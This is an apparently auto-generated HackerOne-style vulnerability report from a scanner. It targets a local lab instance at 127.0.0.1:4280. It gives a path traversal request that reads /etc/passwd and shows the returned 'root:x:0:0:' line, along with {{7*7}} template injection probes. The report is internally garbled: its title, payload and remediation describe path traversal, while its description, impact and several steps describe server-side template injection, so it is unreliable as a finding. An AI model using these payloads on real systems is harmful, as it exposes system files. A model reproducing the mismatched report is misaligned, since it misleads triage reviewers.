# Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal') on 127.0.0.1:4280

> AUTHORIZED SCOPE ONLY — submit only for targets covered by the program's policy and only after you have reproduced the issue yourself. Never submit a scanner guess.

| HackerOne field | Value |
|---|---|
| **Title** | Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal') on 127.0.0.1:4280 |
| **Weakness** | CWE-22 — Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal') |
| **Severity** | High (CVSS 7.5 falls in the High band) |
| **CVSS v3.1** | 7.5 HIGH CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N |
| **Affected asset / endpoint** | http://127.0.0.1:4280/vulnerabilities/fi/?page=../../../../../../etc/passwd |
| **Description** | Template syntax in user input is evaluated by the server-side template engine.<br><br>Detection: A `{{7*7}}` payload was sent and the response contained 49 that was not in the baseline body — arithmetic the template engine performed. |
| **Steps To Reproduce** | 1. Open the affected asset: `http://127.0.0.1:4280/vulnerabilities/fi/?page=../../../../../../etc/passwd`<br>2. Send the parameter with this value: `../../../../../../etc/passwd`<br>3. Observe the response described in the Proof of Concept.<br>4. Repeat with the same request to confirm it is stable (a one-off is not a finding).<br>5. Send <param>={{7*7}} and look for 49 in the response.<br>6. Send {{7*'7'}} to identify the engine family.<br>7. Do NOT escalate to object traversal; report it and let the owner confirm. |
| **Proof of Concept** | ```http<br>GET http://127.0.0.1:4280/vulnerabilities/fi/?page=../../../../../../etc/passwd HTTP/1.1<br>Host: 127.0.0.1:4280<br>User-Agent: (your client)<br>```<br><br>Payload sent (benign marker):<br>```<br>../../../../../../etc/passwd<br>```<br><br>Observed: file content signature (passwd): 'root:x:0:0:' |
| **Impact** | Server-side template injection escalates from arithmetic to reading server variables, files and sometimes executing commands — effectively remote code execution when the engine exposes its object graph. |
| **Remediation** | Normalize and allowlist paths; never build filesystem paths from input. |
| **References** | https://cwe.mitre.org/data/definitions/22.html · https://owasp.org/www-project-top-ten/ |

## Description

Template syntax in user input is evaluated by the server-side template engine.

Detection: A `{{7*7}}` payload was sent and the response contained 49 that was not in the baseline body — arithmetic the template engine performed.

## Steps To Reproduce

1. Open the affected asset: `http://127.0.0.1:4280/vulnerabilities/fi/?page=../../../../../../etc/passwd`
2. Send the parameter with this value: `../../../../../../etc/passwd`
3. Observe the response described in the Proof of Concept.
4. Repeat with the same request to confirm it is stable (a one-off is not a finding).
5. Send <param>={{7*7}} and look for 49 in the response.
6. Send {{7*'7'}} to identify the engine family.
7. Do NOT escalate to object traversal; report it and let the owner confirm.

## Proof of Concept

```http
GET http://127.0.0.1:4280/vulnerabilities/fi/?page=../../../../../../etc/passwd HTTP/1.1
Host: 127.0.0.1:4280
User-Agent: (your client)
```

Payload sent (benign marker):
```
../../../../../../etc/passwd
```

Observed: file content signature (passwd): 'root:x:0:0:'

## Impact

Server-side template injection escalates from arithmetic to reading server variables, files and sometimes executing commands — effectively remote code execution when the engine exposes its object graph.

## Remediation

Normalize and allowlist paths; never build filesystem paths from input.

## References

https://cwe.mitre.org/data/definitions/22.html · https://owasp.org/www-project-top-ten/

## Evidence / attachments

| artifact | file | size |
|---|---|---|
| Validation proof (HTML) | `C:\Users\voodo\Desktop\Scan Suite+\Screenshots\validation\02_ttsi.html` | 5 KB |
| Validation proof (PNG) | `C:\Users\voodo\Desktop\Scan Suite+\Screenshots\validation\02_ttsi.png` | 55 KB |
| Evidence dossier (HTML) | `C:\Users\voodo\Desktop\Scan Suite+\Screenshots\dossiers\02_ttsi.html` | 13 KB |
| Full-scan video (proof of verification) | `C:\Users\voodo\Desktop\Scan Suite+\Screenshots\video\scan_20260912_1610.mp4` | 310 KB |
| Exploit-code HTML captured by the scan | `C:\Users\voodo\Desktop\Scan Suite+\Screenshots\video\20260912_1610_exploits.html` | 2 KB |

_Attach the video and the screenshots. A triage reviewer verifies the reproduction themselves, and the full-scan video shows the scanner's own view of every step._

_Generated 2026-09-12 16:11 by Scan Suite+ h1_export (finding #2, scanner confidence: verified)._